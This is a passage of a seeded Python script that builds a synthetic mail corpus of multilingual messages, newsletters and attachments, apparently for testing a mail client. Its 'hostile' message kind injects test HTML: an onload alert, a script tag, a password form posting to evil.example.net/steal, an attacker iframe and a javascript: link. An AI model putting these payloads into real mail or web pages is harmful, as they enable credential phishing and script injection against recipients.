#!/usr/bin/env python3
"""Writes the mail app's corpus: folders of .eml files, their mbox copies, flags and remote images.

  generate.py <dir> --set small|large      write the store into <dir>
  generate.py <dir> --set small --check    only say whether <dir> holds exactly that store
  generate.py --pin                        rewrite HASHES (after a deliberate change to the corpus)

Seeded and stdlib-only (the four JPEG photos are read from assets/, which
assets/make.py drew once), so every run writes the same bytes on every
machine. Every person and address is invented, on example.com, .org and
.net. SPEC.md §1 says what the store holds and why.
"""
import argparse
import colorsys
import hashlib
import io
import json
import random
import struct
import sys
import zipfile
import zlib
from datetime import datetime, timedelta, timezone
from email import charset as email_charset
from email.header import Header
from email.mime.application import MIMEApplication
from email.mime.image import MIMEImage
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.policy import compat32
from email.utils import format_datetime, formataddr
from pathlib import Path

HERE = Path(__file__).resolve().parent
HASHES = HERE / "HASHES"
SEED = 20261129
NOW = datetime(2026, 11, 27, 12, 0, tzinfo=timezone.utc)
SETS = {"small": 300, "large": 12_000}
FOLDERS = ["Inbox", "Sent", "Archive", "Drafts"]
WIRE = compat32.clone(linesep="\r\n", max_line_length=78)

ME = ("Ada Okafor", "ada@example.com", "en")
PEOPLE = [
    ("Nia Mensah", "nia@example.org", "en"), ("Bjarni Sigurðsson", "bjarni@example.net", "is"),
    ("Guðrún Jónsdóttir", "gudrun@example.net", "is"), ("Þórður Ólafsson", "thordur@example.org", "is"),
    ("Sólveig Árnadóttir", "solveig@example.com", "is"), ("田中 優", "yu.tanaka@example.net", "ja"),
    ("佐藤 花子", "hanako.sato@example.org", "ja"), ("鈴木 健", "ken.suzuki@example.com", "ja"),
    ("ليلى حداد", "layla.haddad@example.org", "ar"), ("عمر الفاسي", "omar@example.net", "ar"),
    ("Chen Wei", "chen.wei@example.com", "en"), ("Dana Kowalski", "dana@example.org", "en"),
    ("Elif Yılmaz", "elif@example.net", "en"), ("Gustavo Pereira", "gustavo@example.com", "en"),
    ("Ingrid Larsen", "ingrid@example.org", "en"), ("Jamal Carter", "jamal@example.net", "en"),
    ("Kavya Nair", "kavya@example.com", "en"), ("Lucía Fernández", "lucia@example.org", "en"),
    ("Mateo Rossi", "mateo@example.net", "en"), ("Oskar Lindqvist", "oskar@example.com", "en"),
    ("Priya Raman", "priya@example.org", "en"), ("Quentin Dubois", "quentin@example.net", "en"),
    ("Rosa Martínez", "rosa@example.com", "en"), ("Tomás Novák", "tomas@example.org", "en"),
    ("Uma Patel", "uma@example.net", "en"), ("Viktor Petrov", "viktor@example.com", "en"),
    ("Wen Li", "wen.li@example.org", "en"), ("Zainab Bello", "zainab@example.net", "en"),
    ("Олег Смирнов", "oleg@example.com", "en"), ("Σοφία Παππά", "sofia@example.org", "en"),
    ("", "noreply@example.com", "en"),
]
SENDERS = [  # newsletters and services: they never get a reply
    ("Northwind Weekly", "news@northwind.example.com"), ("Fabrikam Billing", "billing@fabrikam.example.net"),
    ("Contoso Travel", "trips@contoso.example.org"), ("Tailspin Updates", "updates@tailspin.example.com"),
]
ZONES = [timezone.utc, timezone(timedelta(hours=-5)), timezone(timedelta(hours=9)),
         timezone(timedelta(hours=1)), timezone(timedelta(hours=-8)), timezone(timedelta(hours=3))]

SUBJECTS = {
    "en": ["Budget review for next year", "Notes from Tuesday's planning", "Can we move the design sync?",
           "Draft contract for the vendor", "Travel plans for the offsite", "Invoice 4471 is overdue",
           "Hiring loop feedback", "Quick question about the onboarding guide", "Release checklist",
           "Lunch on Friday?", "Updated floor plan", "The printer on the third floor", "Expense policy changes",
           "Customer interview recap", "Holiday schedule", "Server maintenance window", "Feedback on the mockups",
           "Photos from the team dinner", "Renewal of the support plan", "Accessibility audit results",
           "Agenda for the board meeting", "Welcome to the team", "Roadmap draft for spring",
           "Shipping delay on order 2281", "Workshop slides", "Volunteer day sign-up", "Data export request",
           "Office move timeline", "Thank you!", "Book club: next pick"],
    "is": ["Fundur á fimmtudaginn", "Reikningur fyrir nóvember", "Ferðaáætlun til Akureyrar",
           "Þakkir fyrir síðast", "Breytingar á vaktaplani", "Jólahlaðborð starfsmanna", "Ný útgáfa af handbókinni",
           "Spurning um sumarfrí"],
    "ja": ["来週の打ち合わせについて", "請求書の送付", "新年会のお知らせ", "資料の確認をお願いします",
           "出張の日程", "お見積もりの件", "システム更新のお知らせ", "議事録を共有します"],
    "ar": ["اجتماع الفريق يوم الأحد", "الفاتورة الشهرية", "خطة السفر", "تحديث المشروع", "شكرا على المساعدة",
           "موعد التسليم"],
}
EMOJI = ["🎉", "🚀", "📎", "☕", "✅", "🌋", "📅", "🙏"]
SENTENCES = {
    "en": ["Thanks for sending this over so quickly.", "I had a look this morning and it mostly works for me.",
           "Could you check the numbers in the second table?", "Let me know if Thursday afternoon is better.",
           "I have attached the latest version, with the changes we discussed.",
           "The team agreed to keep the scope as it is for now.", "We still need sign-off from finance.",
           "Happy to jump on a call if that is easier.", "I am out of the office on Monday, back on Tuesday.",
           "The deadline is the end of the month, so there is some room.",
           "Please forward this to anyone I have missed.", "The venue confirmed the booking for forty people.",
           "I think the second option is cleaner, but both would work.",
           "Can we keep the old process until the new one is tested?", "Here is the link to the shared folder.",
           "Nothing urgent, just keeping you in the loop.", "The client liked the direction and asked for more detail.",
           "I fixed the typo on page three.", "We should write this down so the next person knows.",
           "Looking forward to seeing everyone there."],
    "is": ["Takk fyrir síðast, þetta var góður fundur.", "Ég sendi þér skjalið aftur með breytingunum.",
           "Getur þú staðfest tímann fyrir föstudaginn?", "Við hittumst við aðalinnganginn klukkan níu.",
           "Reikningurinn er í viðhenginu.", "Ég verð í fríi alla næstu viku.",
           "Það snjóaði mikið á Akureyri í gær.", "Láttu mig vita ef eitthvað vantar."],
    "ja": ["いつもお世話になっております。", "資料を添付いたしましたので、ご確認ください。",
           "来週の火曜日の午後はいかがでしょうか。", "ご不明な点がございましたら、お知らせください。",
           "請求書を本日お送りしました。", "引き続きよろしくお願いいたします。",
           "会議室は三階の大会議室です。", "変更点は赤字で示してあります。"],
    "ar": ["شكرا على رسالتك.", "أرسلت لك الملف المحدث.", "هل يناسبك الاجتماع يوم الخميس؟",
           "سأكون خارج المكتب الأسبوع القادم.", "الفاتورة مرفقة بهذه الرسالة.", "مع أطيب التحيات."],
}
GREETING = {"en": "Hi {first},", "is": "Sæl/l {first},", "ja": "{first}様", "ar": "مرحبا {first}،"}
CLOSING = {"en": "Best,\n{me}", "is": "Kveðja,\n{me}", "ja": "よろしくお願いいたします。\n{me}", "ar": "مع التحية،\n{me}"}
# Kinds and their weights per message (SPEC §1); replies are plain or alternative.
KINDS = [("plain", 30), ("alternative", 30), ("newsletter", 10), ("related", 5), ("remote", 8),
         ("attachments", 15), ("hostile", 2)]
REMOTE = [f"banner-{n}.png" for n in range(6)] + [f"chart-{n}.png" for n in range(12)]


# ---------------------------------------------------------------- binary parts

def png(width, height, pixel):
    raw = b"".join(b"\x00" + b"".join(bytes(pixel(x, y)) for x in range(width)) for y in range(height))

    def chunk(kind, data):
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))

    return (b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0))
            + chunk(b"IDAT", zlib.compress(raw, 9)) + chunk(b"IEND", b""))


def hue(h, l=0.5, s=0.6):
    return [int(c * 255) for c in colorsys.hls_to_rgb(h % 1, l, s)]


def banner_png(n, w=600, h=200):
    a, b = hue(n / 6, 0.45), hue(n / 6 + 0.15, 0.7)
    return png(w, h, lambda x, y: [int(a[i] + (b[i] - a[i]) * x / w) for i in range(3)]
               if (x // 40 + y // 40) % 5 else [255, 255, 255])


def chart_png(n, w=280, h=160):
    rng = random.Random(SEED + 100 + n)
    bars = [rng.randint(20, h - 20) for _ in range(7)]
    fg = hue(n / 12, 0.45)

    def px(x, y):
        k = (x - 14) // 38
        if 0 <= k < 7 and (x - 14) % 38 < 26 and h - 10 - y < bars[k] and y < h - 10:
            return fg
        return [70, 70, 70] if y == h - 10 else [250, 250, 250]
    return png(w, h, px)


def logo_png(n, size=64):
    fg, bg = hue(n / 8, 0.4), hue(n / 8, 0.92)
    c = size / 2
    return png(size, size, lambda x, y: fg if (x - c) ** 2 + (y - c) ** 2 < (c * 0.7) ** 2 else bg)


def screenshot_png(n, w=480, h=300):
    bg, bar = hue(n / 5, 0.95, 0.2), hue(n / 5, 0.5)
    return png(w, h, lambda x, y: bar if y < 28 else ([200, 200, 200] if x < 120 else bg))


def pdf(title, pages, filler=0):
    """A small valid PDF: text pages in Helvetica, then an optional raw image page of `filler` bytes."""
    objs = []

    def add(body):
        objs.append(body)
        return len(objs)

    font = add(b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>")
    kids = []
    pages_id = len(objs) + 2 * len(pages) + (3 if filler else 0) + 1
    for lines in pages:
        text = "BT /F1 12 Tf 72 740 Td 16 TL " + " ".join(
            "(" + l.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)") + ") '" for l in [title, ""] + lines) + " ET"
        stream = add(b"<< /Length %d >>\nstream\n" % len(text) + text.encode("latin-1") + b"\nendstream")
        kids.append(add(b"<< /Type /Page /Parent %d 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 %d 0 R >> >> /Contents %d 0 R >>"
                        % (pages_id, font, stream)))
    if filler:
        side = int((filler / 3) ** 0.5)
        rng = random.Random(SEED + filler)
        data = bytes(rng.getrandbits(8) for _ in range(side * side * 3))
        img = add(b"<< /Type /XObject /Subtype /Image /Width %d /Height %d /ColorSpace /DeviceRGB /BitsPerComponent 8 /Length %d >>\nstream\n"
                  % (side, side, len(data)) + data + b"\nendstream")
        draw = b"q 540 0 0 540 36 126 cm /Im1 Do Q"
        stream = add(b"<< /Length %d >>\nstream\n" % len(draw) + draw + b"\nendstream")
        kids.append(add(b"<< /Type /Page /Parent %d 0 R /MediaBox [0 0 612 792] /Resources << /XObject << /Im1 %d 0 R >> >> /Contents %d 0 R >>"
                        % (pages_id, img, stream)))
    assert add(b"<< /Type /Pages /Kids [%s] /Count %d >>" % (b" ".join(b"%d 0 R" % k for k in kids), len(kids))) == pages_id
    catalog = add(b"<< /Type /Catalog /Pages %d 0 R >>" % pages_id)
    out = io.BytesIO()
    out.write(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for i, body in enumerate(objs, 1):
        offsets.append(out.tell())
        out.write(b"%d 0 obj\n" % i + body + b"\nendobj\n")
    xref = out.tell()
    out.write(b"xref\n0 %d\n0000000000 65535 f \n" % (len(objs) + 1))
    for off in offsets:
        out.write(b"%010d 00000 n \n" % off)
    out.write(b"trailer\n<< /Size %d /Root %d 0 R >>\nstartxref\n%d\n%%%%EOF\n" % (len(objs) + 1, catalog, xref))
    return out.getvalue()


def zip_bytes(files):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in files:
            info = zipfile.ZipInfo(name, date_time=(2026, 11, 20, 9, 0, 0))
            info.compress_type = zipfile.ZIP_DEFLATED
            z.writestr(info, data)
    return out.getvalue()


def ics(summary, start):
    end = start + timedelta(hours=1)
    f = "%Y%m%dT%H%M%SZ"
    return ("BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:-//ui-framework-review//corpus//EN\r\nMETHOD:REQUEST\r\n"
            "BEGIN:VEVENT\r\nUID:%s@example.com\r\nDTSTAMP:%s\r\nDTSTART:%s\r\nDTEND:%s\r\nSUMMARY:%s\r\n"
            "LOCATION:Room 3B\r\nORGANIZER:mailto:ada@example.com\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n"
            % (start.strftime(f), NOW.strftime(f), start.strftime(f), end.strftime(f), summary)).encode()


def csv_bytes(rng, rows=40):
    lines = ["date,region,orders,revenue"]
    for i in range(rows):
        lines.append(f"2026-{1 + i % 11:02d}-{1 + i % 27:02d},{rng.choice(['North', 'South', 'East', 'West'])},"
                     f"{rng.randint(10, 900)},{rng.randint(1000, 90000)}.{rng.randint(0, 99):02d}")
    return ("\r\n".join(lines) + "\r\n").encode()


PHOTOS = [(HERE / "assets" / f"photo-{n}.jpg") for n in range(1, 5)]


# ---------------------------------------------------------------- text

def first_name(person):
    name, addr, _ = person
    # Japanese names here are written family name first, and the greeting uses the family name.
    return name.split()[0] if name else addr.split("@")[0]


def body_text(rng, lang, to, me_name, n=None):
    pool = SENTENCES[lang]
    n = n or rng.randint(2, 6)
    picks = rng.sample(pool, min(n, len(pool)))
    paras, cur = [], []
    for s in picks:
        cur.append(s)
        if len(cur) >= rng.randint(1, 3):
            paras.append(" ".join(cur) if lang != "ja" else "".join(cur))
            cur = []
    if cur:
        paras.append(" ".join(cur) if lang != "ja" else "".join(cur))
    return "\n\n".join([GREETING[lang].format(first=first_name(to))] + paras + [CLOSING[lang].format(me=me_name)])


def quote(text, who, when):
    lines = [l for l in text.splitlines()][:12]
    return f"On {when.strftime('%a, %d %b %Y at %H:%M')}, {who} wrote:\n" + "\n".join("> " + l if l else ">" for l in lines)


def html_escape(s):
    return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")


def html_from_text(text, lang):
    """The HTML twin of a plain body: paragraphs, one bold phrase, a link. Every tag sits between spaces
    or punctuation, so a tag never joins two words (SPEC §4 body text)."""
    rtl = ' dir="rtl"' if lang == "ar" else ""
    parts = []
    for i, p in enumerate(text.split("\n\n")):
        p = html_escape(p).replace("\n", "<br>\n")
        if i == 1 and lang == "en":
            words = p.split(" ")
            if len(words) > 4:
                words[1] = f"<b>{words[1]}</b>"
                p = " ".join(words)
        parts.append(f"<p{rtl}>{p}</p>")
    parts.append(f'<p{rtl}><a href="https://www.example.org/docs/{abs(hash_str(text)) % 9000 + 1000}">Open in the portal</a></p>')
    return ("<!DOCTYPE html>\n<html><head><meta charset=\"utf-8\"></head>\n"
            '<body style="font-family: Arial, sans-serif; font-size: 14px; color: #222">\n'
            + "\n".join(parts) + "\n</body></html>\n")


def hash_str(s):
    return int(hashlib.sha256(s.encode()).hexdigest()[:8], 16)


def newsletter_html(rng, title, sender, sections, images, cid=None, heavy=False):
    """A 600 px table-layout newsletter with inline CSS and a <style> block, as mail tools write them."""
    rows = []
    hero = images[0] if images else None
    if cid:
        rows.append(f'<tr><td style="padding:0"><img src="cid:{cid}" width="64" height="64" alt="logo" style="display:block;margin:16px auto"></td></tr>')
    if hero:
        rows.append(f'<tr><td style="padding:0"><img src="{hero}" width="600" height="200" alt="" style="display:block;width:100%;height:auto"></td></tr>')
    rows.append(f'<tr><td class="h1" style="padding:24px 32px 8px;font:bold 24px Georgia,serif;color:#1d2b3a">{html_escape(title)}</td></tr>')
    for i, (head, text) in enumerate(sections):
        img = images[1 + i] if heavy and 1 + i < len(images) else None
        cells = f'<td style="padding:8px 32px;font:15px/1.5 Arial,sans-serif;color:#333"><h2 style="font:bold 18px Arial,sans-serif;margin:16px 0 4px;color:#0b5394">{html_escape(head)}</h2><p style="margin:0 0 12px">{html_escape(text)}</p></td>'
        if img:
            cells = (f'<td style="padding:8px 32px"><table role="presentation" width="100%" cellpadding="0" cellspacing="0"><tr>'
                     f'<td width="280" valign="top"><img src="{img}" width="280" height="160" alt="chart {i + 1}"></td>'
                     f'<td valign="top" style="padding-left:16px;font:14px/1.5 Arial,sans-serif;color:#333"><b>{html_escape(head)}</b><br>{html_escape(text)}</td>'
                     f'</tr></table></td>')
        rows.append(f"<tr>{cells}</tr>")
    if heavy:
        body = "".join(f'<tr><td style="padding:4px 8px;border-bottom:1px solid #ddd">{r}</td><td style="padding:4px 8px;border-bottom:1px solid #ddd;text-align:right">{rng.randint(100, 9999)}</td>'
                       f'<td style="padding:4px 8px;border-bottom:1px solid #ddd;text-align:right">{rng.randint(-30, 60)} %</td></tr>'
                       for r in ["North", "South", "East", "West", "Online", "Partners", "Retail", "Wholesale"] * 4)
        rows.append('<tr><td style="padding:16px 32px"><table class="data" width="100%" cellpadding="0" cellspacing="0" style="border-collapse:collapse;font:13px Arial,sans-serif">'
                    '<tr style="background:#0b5394;color:#fff"><th align="left" style="padding:6px 8px">Region</th><th align="right" style="padding:6px 8px">Orders</th><th align="right" style="padding:6px 8px">Change</th></tr>'
                    + body + "</table></td></tr>")
    rows.append('<tr><td style="padding:24px 32px;text-align:center"><a class="button" href="https://www.example.com/read" '
                'style="background:#0b5394;color:#ffffff;padding:12px 24px;border-radius:4px;text-decoration:none;font:bold 15px Arial,sans-serif">Read online</a></td></tr>')
    rows.append(f'<tr><td style="padding:16px 32px;font:12px Arial,sans-serif;color:#888;text-align:center">{html_escape(sender)} · 1 Example Road · '
                '<a href="https://www.example.com/unsubscribe" style="color:#888">Unsubscribe</a></td></tr>')
    return ("<!DOCTYPE html>\n<html><head><meta charset=\"utf-8\"><title>" + html_escape(title) + "</title>\n"
            "<style>\n  body { margin: 0; background: #eef1f5; }\n  .wrap { width: 600px; margin: 0 auto; background: #ffffff; }\n"
            "  .h1 { letter-spacing: -0.5px; }\n  a.button:hover { background: #073763 !important; }\n"
            "  @media (max-width: 620px) { .wrap { width: 100% !important; } }\n</style></head>\n"
            '<body><table role="presentation" width="100%" cellpadding="0" cellspacing="0" style="background:#eef1f5"><tr><td align="center" style="padding:24px 0">\n'
            '<table role="presentation" class="wrap" width="600" cellpadding="0" cellspacing="0" style="background:#ffffff">\n'
            + "\n".join(rows) + "\n</table></td></tr></table></body></html>\n")


NEWS_SECTIONS = [("What shipped", "Three teams shipped their first release this month, and the support queue is shorter than it has been all year."),
                 ("Coming up", "The spring workshop opens for sign-up next week. Seats are limited to sixty."),
                 ("From the community", "Readers sent in more than two hundred photos for the winter contest. The winners are below."),
                 ("Numbers", "Orders grew by twelve per cent and returns fell for the third month in a row."),
                 ("People", "Welcome to the eleven people who joined in November across four offices."),
                 ("Tip of the month", "Keyboard shortcuts are listed under Help, and most of them work in every view.")]


# ---------------------------------------------------------------- messages

def address(person):
    name, addr = person[0], person[1]
    if not name:
        return addr
    return formataddr((name, addr), charset="utf-8") if not name.isascii() else formataddr((name, addr))


def subject_header(s, rng):
    if s.isascii():
        return s
    # Both RFC 2047 forms a reader meets: B (base64) and Q, in UTF-8 and, where it fits, ISO-8859-1.
    try:
        s.encode("iso-8859-1")
        latin = rng.random() < 0.5
    except UnicodeEncodeError:
        latin = False
    return Header(s, "iso-8859-1" if latin else "utf-8").encode()


def text_part(text, rng, subtype="plain", flowed=False):
    try:
        text.encode("iso-8859-1")
        fits_latin = not text.isascii()
    except UnicodeEncodeError:
        fits_latin = False
    if fits_latin and rng.random() < 0.5:
        cs = email_charset.Charset("iso-8859-1")
        cs.body_encoding = email_charset.QP
    else:
        cs = email_charset.Charset("utf-8")
        cs.body_encoding = email_charset.BASE64 if rng.random() < 0.3 else email_charset.QP
    if cs.body_encoding == email_charset.BASE64:
        text = text.replace("\n", "\r\n")  # base64 text is in canonical CRLF form (RFC 2045)
    part = MIMEText(text, subtype, cs)
    del part["MIME-Version"]  # only the top level carries it
    if flowed:
        part.set_param("format", "flowed")
    return part


def attach(data, maintype, subtype, filename):
    if maintype == "image":
        part = MIMEImage(data, subtype)
    else:
        part = MIMEApplication(data, subtype) if maintype == "application" else MIMEText(data.decode(), subtype, "utf-8")
    del part["MIME-Version"]
    part.add_header("Content-Disposition", "attachment", filename=filename)
    return part


class Store:
    def __init__(self, name, count):
        self.name, self.count = name, count
        self.rng = random.Random(f"{SEED}-{name}")
        self.messages = []  # (folder, date, bytes, flags)
        self.n = 0

    def mid(self, rng):
        self.n += 1
        return f"<{self.n:05d}.{rng.getrandbits(32):08x}@mail.example.com>"

    def boundary(self, k):
        return f"=_ufr_{self.n:05d}_{k}"


def fold(store, rng, kind, frm, to, cc, subject, date, lang, text, in_reply_to=None, references=(), extras=None):
    """One message as bytes, plus its Message-ID."""
    mid = store.mid(rng)
    extras = extras or {}
    if kind == "plain" or kind == "reply":
        flowed = lang == "en" and rng.random() < 0.3
        root = text_part(text, rng, flowed=flowed)
    elif kind in ("alternative", "hostile", "remote", "related"):
        html = extras.get("html") or html_from_text(text, lang)
        if kind == "hostile":
            html = html.replace("<body", '<body onload="alert(1)"', 1).replace(
                "</body>", '<script>document.title="pwned"</script>\n<form action="https://evil.example.net/steal"><input name="pw"></form>\n'
                '<iframe src="https://evil.example.net/frame" width="300" height="80"></iframe>\n'
                '<p><a href="javascript:alert(2)">Claim your prize</a></p>\n</body>', 1)
        if kind == "remote":
            pic = rng.choice(REMOTE[:6])
            html = html.replace(
                "</body>", f'<p><img src="http://localhost:8737/remote/{pic}" width="600" height="200" alt="banner"></p>\n</body>', 1)
        alt = MIMEMultipart("alternative", boundary=store.boundary("a"))
        alt.attach(text_part(text, rng))
        if kind == "related":
            cid = f"logo{store.n}@mail.example.com"
            html = html.replace(
                "</body>", f'<p><img src="cid:{cid}" width="64" height="64" alt="logo"></p>\n</body>', 1)
            rel = MIMEMultipart("related", boundary=store.boundary("r"))
            rel.attach(text_part(html, rng, "html"))
            img = MIMEImage(logo_png(store.n % 8), "png")
            del img["MIME-Version"]
            img.add_header("Content-ID", f"<{cid}>")
            img.add_header("Content-Disposition", "inline", filename="logo.png")
            rel.attach(img)
            alt.attach(rel)
        else:
            alt.attach(text_part(html, rng, "html"))
        root = alt
    elif kind == "newsletter":
        html = extras["html"]
        if extras.get("plain"):
            alt = MIMEMultipart("alternative", boundary=store.boundary("a"))
            alt.attach(text_part(extras["plain"], rng))
            if extras.get("cid"):
                rel = MIMEMultipart("related", boundary=store.boundary("r"))
                rel.attach(text_part(html, rng, "html"))
                img = MIMEImage(logo_png(store.n % 8), "png")
                del img["MIME-Version"]
                img.add_header("Content-ID", f"<{extras['cid']}>")
                rel.attach(img)
                alt.attach(rel)
            else:
                alt.attach(text_part(html, rng, "html"))
            root = alt
        else:
            root = text_part(html, rng, "html")
    elif kind == "attachments":
        root = MIMEMultipart("mixed", boundary=store.boundary("m"))
        root.attach(text_part(text, rng))
        for data, maintype, subtype, filename in extras["files"]:
            root.attach(attach(data, maintype, subtype, filename))
    else:
        raise ValueError(kind)
    root["From"] = address(frm)
    root["To"] = ", ".join(address(p) for p in to)
    if cc:
        root["Cc"] = ", ".join(address(p) for p in cc)
    root["Subject"] = subject_header(subject, rng)
    root["Date"] = format_datetime(date)
    root["Message-ID"] = mid
    if in_reply_to:
        root["In-Reply-To"] = in_reply_to
        root["References"] = " ".join(references)
    del root["MIME-Version"]
    root["MIME-Version"] = "1.0"
    # MIME-Version and the content headers come first from the email package; move the
    # addressing headers to the top, where mail programs write them.
    order = ["From", "To", "Cc", "Subject", "Date", "Message-ID", "In-Reply-To", "References", "MIME-Version"]
    head = [(k, v) for k, v in root._headers if k in order]
    rest = [(k, v) for k, v in root._headers if k not in order]
    root._headers = sorted(head, key=lambda kv: order.index(kv[0])) + rest
    for part in root.walk():
        if part is not root:
            del part["MIME-Version"]
    return root.as_bytes(policy=WIRE), mid


def files_for(store, rng, big):
    """An attachment set: (data, maintype, subtype, filename)."""
    choice = rng.choice(["png", "jpeg", "pdf", "ics", "csv", "txt", "zip", "mixed"])
    n = store.n
    out = []
    if choice in ("png", "mixed"):
        out.append((screenshot_png(n % 5), "image", "png", f"screenshot-{n % 50 + 1}.png"))
    if choice in ("jpeg", "mixed"):
        out.append((PHOTOS[n % 4].read_bytes(), "image", "jpeg", f"IMG_{4000 + n % 900}.jpg"))
    if choice == "pdf":
        out.append((pdf("Invoice %d" % (4000 + n % 900), [["Amount due: %d.00" % rng.randint(80, 4000), "Due in 30 days."]]),
                    "application", "pdf", f"invoice-{4000 + n % 900}.pdf"))
    if choice == "ics":
        out.append((ics("Planning", NOW + timedelta(days=rng.randint(1, 30), hours=rng.randint(0, 8))), "text", "calendar", "invite.ics"))
    if choice == "csv":
        out.append((csv_bytes(rng), "text", "csv", "orders-november.csv"))
    if choice == "txt":
        out.append(("Meeting notes\r\n\r\n- Agreed on the scope.\r\n- Next review in two weeks.\r\n".encode(), "text", "plain", "notes.txt"))
    if choice in ("zip", "mixed"):
        out.append((zip_bytes([("notes.txt", b"Notes from the workshop.\n"), ("orders.csv", csv_bytes(rng, 10))]),
                    "application", "zip", "workshop-files.zip"))
    if big:
        out.append((pdf("Full report", [["Large attachment for the bench."]], filler=big), "application", "pdf", "full-report.pdf"))
    return out


def when(rng, max_days=720):
    age = timedelta(minutes=int((rng.random() ** 2.2) * max_days * 24 * 60) + 30)
    return (NOW - age).astimezone(rng.choice(ZONES)).replace(microsecond=0)


def build(set_name):
    count = SETS[set_name]
    store = Store(set_name, count)
    rng = store.rng
    big_pdf = 8 * 1024 * 1024 if set_name == "large" else 1024 * 1024

    def add(folder, date, data, flags):
        store.messages.append((folder, date, data, flags))

    # The two landmarks the session opens (SPEC §1, §9), the newest of their kind.
    q_date = datetime(2026, 11, 26, 9, 0, tzinfo=timezone.utc)
    q_images = [f"http://localhost:8737/remote/{REMOTE[0]}"] + [f"http://localhost:8737/remote/{c}" for c in REMOTE[6:]]
    q_html = newsletter_html(rng, "Quarterly report: November 2026", SENDERS[0][0], NEWS_SECTIONS * 2, q_images, cid=None, heavy=True)
    q_plain = "Quarterly report: November 2026\n\n" + "\n\n".join(f"{h}\n{t}" for h, t in NEWS_SECTIONS * 2)
    data, _ = fold(store, rng, "newsletter", (*SENDERS[0], "en"), [ME], [], "Quarterly report: November 2026", q_date, "en", "",
                   extras={"html": q_html, "plain": q_plain})
    add("Inbox", q_date, data, [])
    s_date = datetime(2026, 11, 25, 15, 30, tzinfo=timezone.utc)
    s_files = [(PHOTOS[i].read_bytes(), "image", "jpeg", f"survey-{i + 1}.jpg") for i in range(3)]
    s_files.append((pdf("Site survey: full report", [["Findings from the site survey.", "See the photos."]] * 3, filler=big_pdf),
                    "application", "pdf", "site-survey-full-report.pdf"))
    surveyor = PEOPLE[3]
    data, _ = fold(store, rng, "attachments", surveyor, [ME], [PEOPLE[0]], "Site survey photos and the full report", s_date, "en",
                   body_text(random.Random(SEED + 7), "en", ME, surveyor[0]), extras={"files": s_files})
    add("Inbox", s_date, data, [])

    weights = [w for _, w in KINDS]
    kinds = [k for k, _ in KINDS]
    # The rare kinds a few times in every store, the small one too, before the weighted mix.
    forced = ["hostile"] * 4 + ["related", "remote", "attachments"] * 2
    while len(store.messages) < count:
        # A thread: mostly one message, a third of them 2–8.
        length = 1 if rng.random() < 0.91 else rng.randint(2, 8)  # a third of the messages end up in threads
        other = rng.choice(PEOPLE)
        lang = other[2] if rng.random() < 0.85 else "en"
        start = when(rng)
        if start > q_date - timedelta(days=3):  # keep the landmarks the newest of their kind
            start -= timedelta(days=3)
        kind = forced.pop() if forced else rng.choices(kinds, weights)[0]
        base_subject = rng.choice(SUBJECTS[lang])
        if rng.random() < 0.05:
            base_subject = f"{rng.choice(EMOJI)} {base_subject}"
        if kind == "newsletter":
            sender = rng.choice(SENDERS)
            title = rng.choice(["Weekly digest", "Your monthly summary", "Winter offers", "Product news",
                                # Earlier quarters' reports, so "quarterly" finds more than the landmark.
                                "Quarterly report: " + start.strftime("%B %Y")
                                if start.month in (2, 5, 8) and start < q_date - timedelta(days=60) else "Product news"])
            images = [f"http://localhost:8737/remote/{rng.choice(REMOTE[:6])}"] if rng.random() < 0.5 else []
            cid = f"logo{store.n + 1}@mail.example.com" if rng.random() < 0.3 else None
            sections = rng.sample(NEWS_SECTIONS, rng.randint(2, 5))
            html = newsletter_html(rng, title, sender[0], sections, images, cid=cid)
            plain = title + "\n\n" + "\n\n".join(f"{h}\n{t}" for h, t in sections) if rng.random() < 0.7 else None
            data, _ = fold(store, rng, "newsletter", (*sender, "en"), [ME], [], title, start, "en", "",
                           extras={"html": html, "plain": plain, "cid": cid if plain else None})
            folder = "Inbox" if NOW - start < timedelta(days=400) and rng.random() < 0.85 else "Archive"
            add(folder, start, data, ["seen"] if rng.random() < (0.4 if folder == "Inbox" else 1) else [])
            continue
        refs = []
        date = start
        last_text, last_from = None, None
        for i in range(length):
            # A thread stops where "now" is rather than piling its replies up just before it.
            if len(store.messages) >= count or date > NOW - timedelta(minutes=10):
                break
            mine = i % 2 == 1 if rng.random() < 0.8 else rng.random() < 0.3
            frm, to = (ME, other) if mine else (other, ME)
            cc = [rng.choice(PEOPLE)] if rng.random() < 0.15 else []
            if rng.random() < 0.03:  # a long Cc list, for "+ n more"
                cc = rng.sample(PEOPLE, 9)
            text = body_text(rng, lang if not mine or lang == "en" else lang, to, frm[0] or frm[1])
            if i and last_text:
                text = text + "\n\n" + quote(last_text, last_from[0] or last_from[1], last_date)
            k = kind if i == 0 else ("reply" if rng.random() < 0.7 else "alternative")
            extras = None
            if k == "attachments":
                # A few more 8 MB PDFs in the large store only, so it holds more than the one the session opens.
                big = big_pdf if set_name == "large" and rng.random() < 0.004 else 0
                extras = {"files": files_for(store, rng, big)}
            subject = base_subject if i == 0 else "Re: " + base_subject
            data, mid = fold(store, rng, k, frm, [to], cc, subject, date, lang, text,
                             in_reply_to=refs[-1] if refs else None, references=list(refs), extras=extras)
            refs.append(mid)
            if mine:
                folder = "Sent"
            else:
                folder = "Inbox" if NOW - date < timedelta(days=400) and rng.random() < 0.9 else "Archive"
            seen = mine or folder == "Archive" or (NOW - date > timedelta(days=4) and rng.random() < 0.97) or rng.random() < 0.3
            flags = (["seen"] if seen else []) + (["flagged"] if rng.random() < 0.06 else [])
            add(folder, date, data, flags)
            last_text, last_from, last_date = text, frm, date
            date = date + timedelta(minutes=rng.randint(5, 3 * 24 * 60))
    # Drafts: a few unfinished replies of mine.
    for i in range(3 if set_name == "small" else 12):
        other = rng.choice(PEOPLE)
        date = when(rng, 30)
